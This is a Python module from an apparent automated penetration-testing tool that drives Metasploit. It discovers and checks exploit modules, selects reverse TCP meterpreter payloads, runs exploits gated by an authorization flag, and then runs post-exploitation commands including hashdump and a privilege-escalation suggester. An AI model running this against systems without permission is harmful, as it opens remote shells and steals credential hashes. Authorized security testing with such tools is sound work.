"""Metasploit module discovery, check runner, option resolver, and controlled executor."""

from __future__ import annotations

import os
import re
import shutil
import socket
import subprocess
import tempfile
import csv
from pathlib import Path
from typing import Callable

from core.models import (
    CandidateModule,
    HostTarget,
    PortService,
    VerificationVerdict,
    VerdictStatus,
)
from verifier.fallback_analyzer import FallbackEvidenceAnalyzer


MODULE_PATH_RE = re.compile(r"^exploit/(?:[A-Za-z0-9_-]+/)*[A-Za-z0-9_-]+$")
MSF_PREFLIGHT_TIMEOUT_SECONDS = 30
SESSION_OPENED_RE = re.compile(
    r"\b(?:meterpreter|command shell|shell)\s+session\s+\d+\s+opened\b",
    re.IGNORECASE,
)
POST_EXPLOIT_METERPRETER_COMMANDS = ("sysinfo", "getuid", "ipconfig", "hashdump")
POST_EXPLOIT_MODULE = "post/multi/recon/local_exploit_suggester"
MSF_EXPLOIT_PATH_RE = re.compile(r"\bexploit/(?:[A-Za-z0-9_-]+/)*[A-Za-z0-9_-]+\b")
MSF_PAYLOAD_PATH_RE = re.compile(r"\bpayload/(?:[A-Za-z0-9_-]+/)+[A-Za-z0-9_-]+\b")
OptionPrompt = Callable[[CandidateModule, list[tuple[str, str]]], dict[str, str]]
AUXILIARY_PROBE_OPTIONS: dict[str, dict[str, str]] = {
    "auxiliary/scanner/smb/smb_ms17_010": {
        "CHECK_DOPU": "false",
        "CHECK_ARCH": "false",
        "CHECK_PIPE": "false",
    },
    "auxiliary/scanner/rdp/cve_2019_0708_bluekeep": {
        "ACTION": "Scan",
    },
    "auxiliary/scanner/smtp/smtp_ntlm_domain": {
        "EHLO_DOMAIN": "localhost",
    },
}


def discover_msf_modules(
    custom_roots: list[str] | None = None,
    msf_path: str = "",
    ruby_exec: bool = False,  # noqa: ARG001  (reserved for future RC-based discovery)
) -> list[str]:
    """Discover local Metasploit exploit module paths.

    Searches, in order:
    1. ``custom_roots`` supplied by the caller.
    2. The directory next to the resolved ``msf_path`` binary
       (``<msf_prefix>/modules/exploits``).
    3. ``$MSF_MODULES_PATH`` environment variable.
    4. Well-known system install locations.
    """
    roots: list[Path] = []
    for r in custom_roots or []:
        p = Path(r).expanduser()
        if p.is_dir():
            roots.append(p)

    # Derive a modules root from the msfconsole binary location when given.
    resolved_binary = msf_path or shutil.which("msfconsole") or ""
    if resolved_binary:
        binary_path = Path(resolved_binary).expanduser().resolve()
        # msfconsole typically lives at <prefix>/bin/msfconsole; modules are at
        # <prefix>/modules/exploits  or  <prefix>/embedded/framework/modules/exploits
        for candidate in (
            binary_path.parent.parent / "modules" / "exploits",
            binary_path.parent.parent / "embedded" / "framework" / "modules" / "exploits",
        ):
            if candidate.is_dir():
                roots.append(candidate)

    env_root = os.environ.get("MSF_MODULES_PATH", "").strip()
    if env_root:
        p = Path(env_root).expanduser()
        roots.append(p / "exploits" if p.name == "modules" else p)

    roots.extend(
        [
            Path("/opt/metasploit-framework/embedded/framework/modules/exploits"),
            Path("/usr/share/metasploit-framework/modules/exploits"),
            Path("/usr/local/share/metasploit-framework/modules/exploits"),
        ]
    )

    modules: set[str] = set()
    seen_roots: set[str] = set()
    for root in roots:
        try:
            resolved = root.resolve()
        except OSError:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen_roots or not resolved.is_dir():
            continue
        seen_roots.add(key)

        for current_root, dirs, files in os.walk(resolved):
            dirs.sort()
            for fname in files:
                if not fname.endswith(".rb"):
                    continue
                rel = Path(current_root, fname).relative_to(resolved)
                mod_path = rel.with_suffix("").as_posix()
                if mod_path and not mod_path.startswith("../"):
                    modules.add("exploit/" + mod_path)

    return sorted(modules)


def _quote_rc_value(val: str) -> str:
    text = str(val)
    if any(ord(ch) < 32 or ord(ch) == 127 for ch in text):
        raise ValueError("Metasploit RC values cannot contain control characters")
    escaped = text.replace("\\", "\\\\").replace('"', '\\"')
    return f'"{escaped}"'


def _classify_check_output(raw_text: str, returncode: int) -> tuple[str, VerdictStatus | None, str]:
    """Map msfconsole check output into a classification label and optional direct verdict."""
    text = (raw_text or "").lower()

    if re.search(
        r"\b(?:target is not vulnerable|target is not exploitable|not exploitable|"
        r"not vulnerable|does not appear to be vulnerable|doesn't appear to be vulnerable|"
        r"appears safe|checkcode::safe)\b",
        text,
    ):
        return "safe", VerdictStatus.NOT_VULNERABLE, "Target reported safe / not vulnerable by MSF check"

    if re.search(r"\b(?:checkcode::vulnerable|target is vulnerable)\b", text):
        return "vulnerable", VerdictStatus.CONFIRMED_VULNERABLE, "Target confirmed vulnerable by MSF check"

    if re.search(r"\b(?:checkcode::appears|target appears to be vulnerable)\b", text):
        return "appears", None, "MSF check reported target appears vulnerable (corroboration needed)"

    if re.search(r"\bcheckcode::detected\b", text):
        return "detected", None, "Service/version detected by MSF check (vulnerability unconfirmed)"

    if "optionvalidateerror" in text or re.search(r"(?:failed|unable) to validate\b", text):
        return "needs_config", None, "MSF module option validation failed"

    if re.search(
        r"(?:does not support|doesn't support|not supported|unsupported)\s+(?:the\s+)?check|"
        r"undefined method ['\"]check['\"]|notimplementederror",
        text,
    ):
        return "unsupported", None, "Module explicitly reports that its check method is unsupported"

    if returncode != 0:
        return "error", None, f"msfconsole exited with status {returncode}"

    return "inconclusive", None, "MSF produced no definitive CheckCode; support or result is unknown"


def _parse_option_table(raw_text: str) -> dict[str, tuple[str, bool, str]] | None:
    """Return option names, current values, required flags, and descriptions."""
    options: dict[str, tuple[str, bool, str]] = {}
    in_table = False
    row_re = re.compile(r"^\s*(\S+)\s+(.*?)\s{2,}(yes|no)\s{2,}(.*)$", re.IGNORECASE)
    for line in (raw_text or "").splitlines():
        lowered = line.lower()
        if in_table and options and any(
            heading in lowered
            for heading in ("payload options", "exploit target", "target options")
        ):
            break
        if "name" in lowered and "current setting" in lowered and "required" in lowered:
            if options:
                break
            in_table = True
            continue
        if not in_table:
            continue
        if not line.strip():
            continue
        if re.match(r"^\s*\+[-+]+\s*$", line):
            continue
        match = row_re.match(line)
        if not match:
            # Metasploit wraps long descriptions onto indented continuation
            # lines. Ignore those lines; a following option table has its own
            # "Name / Current Setting / Required" header and will be parsed too.
            continue
        name, current, is_required, description = match.groups()
        options[name.upper()] = (
            current.strip(), is_required.lower() == "yes", description.strip(),
        )
    return options or None


def _parse_required_options(raw_text: str) -> set[str] | None:
    """Extract required option names from the Metasploit 'show options' table."""
    options = _parse_option_table(raw_text)
    if options is None:
        return None
    return {name for name, (_current, required, _description) in options.items() if required}


def _missing_required_options(
    raw_text: str,
    supplied: dict[str, str],
) -> list[str] | None:
    """Return missing required options, or None when the schema is unavailable.

    RHOSTS/RHOST and RPORT are supplied by the target itself; every other
    required option must be explicitly present in the existing module options.
    """
    built_in = {"RHOST", "RHOSTS", "RPORT"}
    normalized = {
        str(key).strip().upper(): str(value).strip()
        for key, value in (supplied or {}).items()
    }
    required = _parse_required_options(raw_text)
    if required is None:
        return None
    options = _parse_option_table(raw_text) or {}
    for name, (current, is_required, _description) in options.items():
        if is_required and current:
            normalized.setdefault(name, current)
    return sorted(
        name for name in required
        if name not in built_in and not normalized.get(name)
    )


def _required_option_prompts(
    raw_text: str,
    supplied: dict[str, str],
) -> list[tuple[str, str]]:
    """Return missing required option names and their Metasploit descriptions."""
    options = _parse_option_table(raw_text) or {}
    missing = set(_missing_required_options(raw_text, supplied) or [])
    return [
        (name, description)
        for name, (_current, required, description) in options.items()
        if required and name in missing
    ]


def _redact_option_values(raw_text: str, options: dict[str, str]) -> str:
    """Keep option values typed for this run out of saved tool output."""
    redacted = raw_text or ""
    values = sorted(
        {str(value) for value in options.values() if str(value)},
        key=len,
        reverse=True,
    )
    for value in values:
        redacted = redacted.replace(value, "[configured value]")
    return redacted


def detect_lhost(target: str) -> str:
    """Select the local source address the OS would route toward a target."""
    try:
        addresses = socket.getaddrinfo(target, None, type=socket.SOCK_DGRAM)
    except OSError:
        return ""
    for family, socktype, proto, _canonname, sockaddr in addresses:
        try:
            probe = socket.socket(family, socktype, proto)
        except OSError:
            return ""
        try:
            port = 9
            destination = (sockaddr[0], port, *sockaddr[2:]) if family == socket.AF_INET6 else (sockaddr[0], port)
            probe.connect(destination)
            local = str(probe.getsockname()[0])
            if local and local not in ("0.0.0.0", "::"):
                return local
        except OSError:
            continue
        finally:
            probe.close()
    return ""


def choose_compatible_payload(
    payloads: list[str],
    target: HostTarget | None = None,
) -> str:
    """Choose a reverse TCP payload that fits the target clues when possible."""
    if not payloads:
        return ""
    identity = " ".join((target.os_name, target.architecture)).lower() if target else ""
    if not identity.strip():
        return ""
    os_tokens = (
        ("windows",) if "windows" in identity else
        ("linux",) if "linux" in identity else
        ("osx", "macos") if any(x in identity for x in ("mac os", "macos", "darwin", "os x")) else
        ("bsd",) if "bsd" in identity else
        ("solaris",) if any(x in identity for x in ("solaris", "sunos")) else
        ("aix",) if "aix" in identity else
        ()
    )
    arch = (target.architecture or "").lower() if target else ""
    arch_tokens = (
        ("x64", "x86_64", "amd64") if any(x in arch for x in ("x64", "x86_64", "amd64")) else
        ("x86", "i386", "i686") if any(x in arch for x in ("x86", "i386", "i686")) else
        ("aarch64", "arm64") if any(x in arch for x in ("aarch64", "arm64")) else
        ()
    )
    if not os_tokens and not arch_tokens:
        return ""
    wants_x86 = bool(arch_tokens and arch_tokens[0] == "x86")

    def architecture_matches(payload: str) -> bool:
        lower = payload.lower()
        if not arch_tokens:
            return True
        if any(f"/{token}/" in lower for token in arch_tokens):
            return True
        # Metasploit's unqualified Windows payload paths are the x86 variants;
        # x64 payloads carry an explicit x64 path component.
        return wants_x86 and "windows/" in lower and "/x64/" not in lower

    candidates = [p for p in payloads if "reverse_tcp" in p]
    if not candidates:
        candidates = list(payloads)

    def score(payload: str) -> tuple[int, int, int, str]:
        lower = payload.lower()
        os_score = int(any(token in lower for token in os_tokens)) if os_tokens else 0
        arch_score = int(architecture_matches(lower)) if arch_tokens else 0
        meterpreter_score = int("meterpreter" in lower)
        return (-os_score, -arch_score, -meterpreter_score, lower)

    selected = sorted(candidates, key=score)[0]
    if os_tokens and not any(token in selected.lower() for token in os_tokens):
        return ""
    if arch_tokens and not architecture_matches(selected):
        return ""
    return selected


class MetasploitRunner:
    """Runs non-destructive check probes and authorized exploit execution via msfconsole."""

    def __init__(
        self,
        msf_path: str = "",
        ruby_exec: bool = False,
        workspace: str = "default",
        lhost: str = "",
        lport: int = 4444,
        msf_options: dict[str, str] | None = None,
        msf_module_options: dict[str, dict[str, str]] | None = None,
        option_prompt: OptionPrompt | None = None,
        timeout: int = 180,
        use_sudo: bool = False,
        fallback_analyzer: FallbackEvidenceAnalyzer | None = None,
        runner: Callable[[list[str], int], subprocess.CompletedProcess[str]] | None = None,
    ) -> None:
        self.msf_path = msf_path or shutil.which("msfconsole") or "msfconsole"
        self.ruby_exec = ruby_exec
        self.workspace = workspace or "default"
        self.lhost = lhost
        self.lport = int(lport)
        self.msf_options = {
            str(key).strip().upper(): str(value)
            for key, value in (msf_options or {}).items()
            if str(key).strip() and str(value).strip()
        }
        self.msf_module_options = {
            str(module).strip(): {
                str(key).strip().upper(): str(value)
                for key, value in options.items()
                if str(key).strip() and str(value).strip()
            }
            for module, options in (msf_module_options or {}).items()
            if str(module).strip() and isinstance(options, dict)
        }
        self.option_prompt = option_prompt
        self._resolved_module_options: dict[tuple[str, str, int, str], dict[str, str]] = {}
        self.timeout = timeout
        self.use_sudo = use_sudo
        self.fallback = fallback_analyzer or FallbackEvidenceAnalyzer()
        self._runner = runner or self._default_run

    @staticmethod
    def _default_run(args: list[str], timeout: int) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            args,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            check=False,
        )

    def _build_command(self, rc_path: str) -> list[str]:
        cmd: list[str] = []
        if self.use_sudo and shutil.which("sudo"):
            cmd.extend(["sudo", "-n"])
        if self.ruby_exec:
            cmd.append("ruby")
        cmd.extend([self.msf_path, "-q", "-r", rc_path])
        return cmd

    def _configured_options_for_candidate(
        self, candidate: CandidateModule,
    ) -> dict[str, str]:
        """Merge option defaults and expand target-specific config placeholders."""
        merged = {
            **self.msf_options,
            **self.msf_module_options.get("*", {}),
            **self.msf_module_options.get(candidate.module, {}),
            **(candidate.module_options or {}),
        }
        substitutions = {
            "{{TARGET_IP}}": candidate.target_ip,
            "{{TARGET_PORT}}": str(candidate.port),
            "{{LHOST}}": self.lhost or detect_lhost(candidate.target_ip),
            "{{LPORT}}": str(self.lport),
        }
        expanded: dict[str, str] = {}
        for name, raw_value in merged.items():
            value = raw_value
            for token, replacement in substitutions.items():
                value = value.replace(token, replacement)
            expanded[name] = value
        return expanded

    def _execute_rc(
        self,
        lines: list[str],
        timeout: int | None = None,
    ) -> tuple[str, int]:
        rc_file = tempfile.NamedTemporaryFile(mode="w", suffix=".rc", delete=False, encoding="utf-8")
        try:
            rc_file.write("\n".join(lines) + "\n")
            rc_file.flush()
            rc_path = rc_file.name
        finally:
            rc_file.close()

        try:
            proc = self._runner(self._build_command(rc_path), timeout or self.timeout)
            combined = f"{proc.stdout or ''}\n{proc.stderr or ''}".strip()
            return combined, proc.returncode
        except subprocess.TimeoutExpired as exc:
            out = exc.stdout if isinstance(exc.stdout, str) else ""
            limit = timeout or self.timeout
            return f"{out}\n[timeout after {limit}s]".strip(), 124
        except OSError as exc:
            return f"[launch error: {exc}]", 1
        finally:
            try:
                os.unlink(rc_path)
            except OSError:
                pass

    def preflight_check(self) -> tuple[bool, str]:
        """Verify that msfconsole is reachable before running any RC files.

        Returns ``(True, path)`` on success or ``(False, error_message)`` on failure.
        """
        binary = shutil.which(self.msf_path) or (
            self.msf_path if Path(self.msf_path).is_file() else None
        )
        if not binary:
            return False, (
                f"msfconsole not found: '{self.msf_path}' is not on PATH and is not a file. "
                "Install Metasploit or pass --msf-path / set MSFCONSOLE_PATH."
            )
        try:
            proc = subprocess.run(
                [binary, "--version"],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=MSF_PREFLIGHT_TIMEOUT_SECONDS,
                check=False,
            )
            version_line = (proc.stdout or proc.stderr or "").strip().splitlines()[0] if (proc.stdout or proc.stderr) else ""
            return True, version_line or binary
        except FileNotFoundError:
            return False, f"msfconsole binary not executable: '{binary}'"
        except subprocess.TimeoutExpired:
            return False, (
                f"msfconsole --version did not respond within "
                f"{MSF_PREFLIGHT_TIMEOUT_SECONDS}s (binary: '{binary}'); "
                "Metasploit checks were skipped. If this is the first run, "
                "let Metasploit finish initializing and retry."
            )
        except OSError as exc:
            return False, f"OS error launching msfconsole: {exc}"

    def search_exploit_modules(
        self,
        queries: list[str],
    ) -> tuple[list[str], dict[str, str], str, int]:
        """Run native Metasploit searches and return exploit paths plus check support."""
        safe_queries = [
            query.strip() for query in queries
            if query and re.fullmatch(
                r"(?:type:exploit|cve:[A-Za-z0-9_.-]+|name:[A-Za-z0-9_.+-]+|platform:[A-Za-z0-9_.+-]+)(?:\s+(?:type:exploit|cve:[A-Za-z0-9_.-]+|name:[A-Za-z0-9_.+-]+|platform:[A-Za-z0-9_.+-]+))*",
                query.strip(),
                re.IGNORECASE,
            )
        ]
        if not safe_queries:
            return [], {}, "", 0

        check_support: dict[str, str] = {}
        modules: list[str] = []
        with tempfile.TemporaryDirectory(prefix="autosploit-msf-search-") as search_dir:
            output_files: list[Path] = []
            lines: list[str] = []
            for index, query in enumerate(dict.fromkeys(safe_queries)):
                output_file = Path(search_dir) / f"search_{index}.csv"
                output_files.append(output_file)
                lines.append(f"search -o {_quote_rc_value(output_file)} {query}")
            lines.append("exit -y")
            output, code = self._execute_rc(lines, timeout=max(self.timeout, 300))

            for output_file in output_files:
                try:
                    with output_file.open(newline="", encoding="utf-8", errors="replace") as stream:
                        rows = list(csv.reader(stream))
                except OSError:
                    continue
                check_index: int | None = None
                for row in rows:
                    normalized = [cell.strip().lower() for cell in row]
                    if "check" in normalized and any(cell in ("name", "fullname") for cell in normalized):
                        check_index = normalized.index("check")
                        continue
                    found = next(
                        (match.group(0) for cell in row
                         if (match := MSF_EXPLOIT_PATH_RE.search(cell))),
                        "",
                    )
                    if not found:
                        continue
                    modules.append(found)
                    if check_index is not None and check_index < len(row):
                        check_value = row[check_index].strip().lower()
                        if check_value in {"yes", "no"}:
                            check_support[found] = "supported" if check_value == "yes" else "unsupported"

        if not modules:
            modules.extend(MSF_EXPLOIT_PATH_RE.findall(output))
        return list(dict.fromkeys(modules)), check_support, output, code

    def verify_candidate(
        self,
        candidate: CandidateModule,
        target: HostTarget | None = None,
        service: PortService | None = None,
        nvd_by_cve: dict[str, dict] | None = None,
        dry_run: bool = False,
    ) -> VerificationVerdict:
        """Inspect required options, run a non-destructive check, then classify its evidence."""
        if not MODULE_PATH_RE.fullmatch(candidate.module):
            return self.fallback.analyze(
                candidate,
                target=target,
                service=service,
                nvd_by_cve=nvd_by_cve,
                reason_prefix="Invalid or non-exploit module path; used evidence fallback",
            )

        if dry_run:
            return self.fallback.analyze(
                candidate,
                target=target,
                service=service,
                nvd_by_cve=nvd_by_cve,
                reason_prefix="Dry-run mode enabled; skipped live MSF check",
            )

        if candidate.check_support == "unsupported":
            fallback_verdict = self.fallback.analyze(
                candidate,
                target=target,
                service=service,
                nvd_by_cve=nvd_by_cve,
                reason_prefix="Metasploit search reports that this module does not support check",
            )
            fallback_verdict.method = "msf_search_unsupported_fallback"
            return fallback_verdict

        configured_options = self._configured_options_for_candidate(candidate)
        effective_lhost = configured_options.get("LHOST") or self.lhost or detect_lhost(candidate.target_ip)
        if effective_lhost:
            configured_options.setdefault("LHOST", effective_lhost)
        effective_lport = configured_options.get("LPORT") or str(self.lport)
        configured_options.setdefault("LPORT", effective_lport)
        inspect_lines = [
            f"use {_quote_rc_value(candidate.module)}",
            f"set RHOSTS {_quote_rc_value(candidate.target_ip)}",
            f"set RPORT {_quote_rc_value(str(candidate.port))}",
            "show options",
            "show payloads",
            "exit -y",
        ]
        option_output, option_code = self._execute_rc(inspect_lines)
        if option_code != 0:
            if option_code == 124:
                summary = (
                    f"MSF option inspection timed out after {self.timeout}s; "
                    "verification was skipped because required options could not be checked"
                )
                method = "msf_option_inspection_timeout"
            else:
                summary = "MSF option inspection failed; verification was skipped"
                method = "msf_option_inspection_error"
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.INCONCLUSIVE,
                method=method,
                confidence="low",
                summary=summary,
                evidence=[summary],
                raw_output=option_output,
            )

        payloads = list(dict.fromkeys(MSF_PAYLOAD_PATH_RE.findall(option_output)))
        requested_payload = configured_options.get("PAYLOAD", "")
        selected_payload = requested_payload or choose_compatible_payload(payloads, target)
        if selected_payload:
            configured_options["PAYLOAD"] = selected_payload
            payload_inspect_lines = [
                f"use {_quote_rc_value(candidate.module)}",
                f"set RHOSTS {_quote_rc_value(candidate.target_ip)}",
                f"set RPORT {_quote_rc_value(str(candidate.port))}",
                f"set PAYLOAD {_quote_rc_value(selected_payload)}",
            ]
            if configured_options.get("LHOST"):
                payload_inspect_lines.append(
                    f"set LHOST {_quote_rc_value(configured_options['LHOST'])}"
                )
            payload_inspect_lines.extend([
                f"set LPORT {_quote_rc_value(effective_lport)}",
                "show options",
                "exit -y",
            ])
            option_output, option_code = self._execute_rc(payload_inspect_lines)
            if option_code != 0:
                summary = "MSF payload configuration failed; verification was skipped"
                return VerificationVerdict(
                    candidate=candidate,
                    status=VerdictStatus.INCONCLUSIVE,
                    method="msf_payload_configuration_error",
                    confidence="low",
                    summary=summary,
                    evidence=[summary],
                    raw_output=_redact_option_values(option_output, configured_options),
                )

        option_schema = _parse_option_table(option_output)
        missing_options = _missing_required_options(option_output, configured_options)
        if missing_options is None:
            summary = "MSF option schema could not be read; verification was skipped"
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.INCONCLUSIVE,
                method="msf_option_validation",
                confidence="low",
                summary=summary,
                evidence=[summary],
                raw_output=option_output,
            )
        if missing_options and self.option_prompt:
            prompted = self.option_prompt(
                candidate,
                _required_option_prompts(option_output, configured_options),
            )
            configured_options.update({
                str(name).strip().upper(): str(value).strip()
                for name, value in (prompted or {}).items()
                if str(name).strip() and str(value).strip()
            })
            missing_options = _missing_required_options(option_output, configured_options)
        if missing_options:
            option_details = option_schema or {}
            missing_text = "; ".join(
                f"{name}: {option_details.get(name, ('', True, 'No description supplied'))[2]}"
                for name in missing_options
            )
            summary = (
                "MSF check skipped; provide the missing required setting(s): "
                f"{missing_text}"
            )
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.INCONCLUSIVE,
                method="msf_option_validation",
                confidence="low",
                summary=summary,
                evidence=[summary],
                raw_output=option_output,
            )

        supported_options = set(option_schema or {})
        selected_payload = configured_options.get("PAYLOAD", "")
        configured_options = {
            name: value for name, value in configured_options.items()
            if name.upper() in supported_options
        }
        if selected_payload:
            configured_options["PAYLOAD"] = selected_payload
        applied_options: dict[str, str] = {}
        for name in ("LHOST", "LPORT", "PAYLOAD"):
            value = configured_options.get(name)
            if value:
                applied_options[name] = value
        candidate.module_options = {
            **(candidate.module_options or {}),
            **applied_options,
        }
        self._resolved_module_options[
            (candidate.module, candidate.target_ip, candidate.port, candidate.protocol)
        ] = dict(configured_options)
        rc_lines = [
            f"use {_quote_rc_value(candidate.module)}",
            f"set RHOSTS {_quote_rc_value(candidate.target_ip)}",
            f"set RPORT {_quote_rc_value(str(candidate.port))}",
        ]
        for opt_k, opt_v in configured_options.items():
            rc_lines.append(f"set {_quote_rc_value(str(opt_k).upper())} {_quote_rc_value(str(opt_v))}")
        rc_lines.extend(["check", "exit -y"])
        output, code = self._execute_rc(rc_lines)
        label, direct_verdict, summary = _classify_check_output(output, code)
        safe_output = _redact_option_values(output, configured_options)

        if code == 124:
            summary = f"MSF check timed out after {self.timeout}s; vulnerability status is inconclusive"
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.INCONCLUSIVE,
                method="msf_check_timeout",
                confidence="low",
                summary=summary,
                evidence=[summary],
                raw_output=safe_output,
            )
        if label == "error":
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.INCONCLUSIVE,
                method="msf_check_error",
                confidence="low",
                summary=f"MSF check failed: {summary}; vulnerability status is unknown",
                evidence=[summary],
                raw_output=safe_output,
            )

        if direct_verdict == VerdictStatus.CONFIRMED_VULNERABLE:
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.CONFIRMED_VULNERABLE,
                method="msf_check",
                confidence="high",
                summary=summary,
                evidence=[summary, *candidate.reasons],
                raw_output=safe_output,
            )

        if direct_verdict == VerdictStatus.NOT_VULNERABLE:
            return VerificationVerdict(
                candidate=candidate,
                status=VerdictStatus.NOT_VULNERABLE,
                method="msf_check",
                confidence="high",
                summary=summary,
                evidence=[summary],
                raw_output=safe_output,
            )

        # Automatic fallback for unsupported, unknown, appears, detected, or option/error cases
        fallback_verdict = self.fallback.analyze(
            candidate,
            target=target,
            service=service,
            nvd_by_cve=nvd_by_cve,
            reason_prefix=f"MSF check ({label}): {summary}",
        )
        if label == "unsupported":
            fallback_verdict.method = "msf_check_unsupported_fallback"
        elif label in ("appears", "detected", "inconclusive"):
            fallback_verdict.method = f"msf_check_{label}_fallback"
        return fallback_verdict

    def run_auxiliary_probe(
        self,
        module: str,
        target_ip: str,
        port: int,
    ) -> tuple[str, int]:
        """Run one narrowly allowlisted auxiliary probe against a single service."""
        if module not in AUXILIARY_PROBE_OPTIONS:
            raise ValueError(f"Auxiliary probe is not allowlisted: {module}")
        if not 1 <= int(port) <= 65535:
            raise ValueError(f"Invalid auxiliary target port: {port}")

        rc_lines = [
            f"use {_quote_rc_value(module)}",
            f"set RHOSTS {_quote_rc_value(target_ip)}",
            f"set RPORT {_quote_rc_value(str(int(port)))}",
            "set THREADS 1",
        ]
        for name, value in AUXILIARY_PROBE_OPTIONS[module].items():
            rc_lines.append(f"set {name} {_quote_rc_value(value)}")
        rc_lines.extend(["run", "exit -y"])
        return self._execute_rc(rc_lines)

    def execute_authorized_exploit(
        self,
        verdict: VerificationVerdict,
        dry_run: bool = False,
        target: HostTarget | None = None,
    ) -> dict[str, object]:
        """Execute a single explicitly authorized exploit module and inspect session output."""
        cand = verdict.candidate
        if not verdict.authorized_for_exploit:
            return {
                "module": cand.module,
                "target": f"{cand.target_ip}:{cand.port}",
                "status": "skipped_unauthorized",
                "sessions": [],
            }

        if dry_run:
            return {
                "module": cand.module,
                "target": f"{cand.target_ip}:{cand.port}",
                "status": "dry_run",
                "sessions": [],
            }

        candidate_key = (cand.module, cand.target_ip, cand.port, cand.protocol)
        configured_options = {
            **self._configured_options_for_candidate(cand),
            **self._resolved_module_options.get(candidate_key, {}),
            **(cand.module_options or {}),
        }
        effective_lhost = configured_options.get("LHOST") or self.lhost or detect_lhost(cand.target_ip)
        if effective_lhost:
            configured_options.setdefault("LHOST", effective_lhost)
        effective_lport = configured_options.get("LPORT") or str(self.lport)
        configured_options.setdefault("LPORT", effective_lport)
        inspect_lines = [
            f"use {_quote_rc_value(cand.module)}",
            f"set RHOSTS {_quote_rc_value(cand.target_ip)}",
            f"set RPORT {_quote_rc_value(str(cand.port))}",
            "show options",
            "show payloads",
            "exit -y",
        ]
        option_output, option_code = self._execute_rc(inspect_lines)
        if option_code != 0:
            return {
                "module": cand.module,
                "target": f"{cand.target_ip}:{cand.port}/{cand.protocol}",
                "status": "option_inspection_failed",
                "sessions": [],
                "raw_output": option_output,
            }
        payloads = list(dict.fromkeys(MSF_PAYLOAD_PATH_RE.findall(option_output)))
        selected_payload = configured_options.get("PAYLOAD", "") or choose_compatible_payload(
            payloads, target,
        )
        if selected_payload:
            configured_options["PAYLOAD"] = selected_payload
            payload_inspect_lines = [
                f"use {_quote_rc_value(cand.module)}",
                f"set RHOSTS {_quote_rc_value(cand.target_ip)}",
                f"set RPORT {_quote_rc_value(str(cand.port))}",
                f"set PAYLOAD {_quote_rc_value(selected_payload)}",
            ]
            if configured_options.get("LHOST"):
                payload_inspect_lines.append(
                    f"set LHOST {_quote_rc_value(configured_options['LHOST'])}"
                )
            payload_inspect_lines.extend([
                f"set LPORT {_quote_rc_value(effective_lport)}",
                "show options",
                "exit -y",
            ])
            option_output, option_code = self._execute_rc(payload_inspect_lines)
            if option_code != 0:
                return {
                    "module": cand.module,
                    "target": f"{cand.target_ip}:{cand.port}/{cand.protocol}",
                    "status": "payload_configuration_failed",
                    "sessions": [],
                    "raw_output": _redact_option_values(option_output, configured_options),
                }
        option_schema = _parse_option_table(option_output)
        if option_schema is None:
            return {
                "module": cand.module,
                "target": f"{cand.target_ip}:{cand.port}/{cand.protocol}",
                "status": "option_schema_unavailable",
                "sessions": [],
                "raw_output": option_output,
            }
        missing_options = _missing_required_options(option_output, configured_options)
        if missing_options:
            return {
                "module": cand.module,
                "target": f"{cand.target_ip}:{cand.port}/{cand.protocol}",
                "status": "missing_required_options",
                "missing_options": missing_options,
                "sessions": [],
                "raw_output": option_output,
            }
        supported_options = set(option_schema)
        selected_payload = configured_options.get("PAYLOAD", "")
        configured_options = {
            name: value for name, value in configured_options.items()
            if name.upper() in supported_options
        }
        if selected_payload:
            configured_options["PAYLOAD"] = selected_payload
        rc_lines = [
            f"use {_quote_rc_value(cand.module)}",
            f"set RHOSTS {_quote_rc_value(cand.target_ip)}",
            f"set RPORT {_quote_rc_value(str(cand.port))}",
        ]
        for opt_k, opt_v in configured_options.items():
            rc_lines.append(f"set {_quote_rc_value(str(opt_k).upper())} {_quote_rc_value(str(opt_v))}")
        # Keep the same msfconsole process alive after the authorized exploit so
        # the newly created session remains available for the requested post phase.
        rc_lines.extend(["exploit -z", "sleep 2"])
        rc_lines.extend(
            f"sessions -C {_quote_rc_value(command)}"
            for command in POST_EXPLOIT_METERPRETER_COMMANDS
        )
        rc_lines.append(f"sessions -s {_quote_rc_value(POST_EXPLOIT_MODULE)}")
        rc_lines.append("exit -y")

        output, code = self._execute_rc(rc_lines, timeout=max(self.timeout, 600))
        safe_output = _redact_option_values(output, configured_options)
        sessions = [line.strip() for line in output.splitlines() if SESSION_OPENED_RE.search(line)]
        status = "session_opened" if sessions else ("completed_no_session" if code == 0 else f"exit_{code}")
        return {
            "module": cand.module,
            "target": f"{cand.target_ip}:{cand.port}/{cand.protocol}",
            "status": status,
            "sessions": sessions,
            "post_exploitation": {
                "status": "attempted" if sessions else "skipped_no_session",
                "meterpreter_commands": list(POST_EXPLOIT_METERPRETER_COMMANDS),
                "post_module": POST_EXPLOIT_MODULE,
            },
            "raw_output": safe_output,
        }
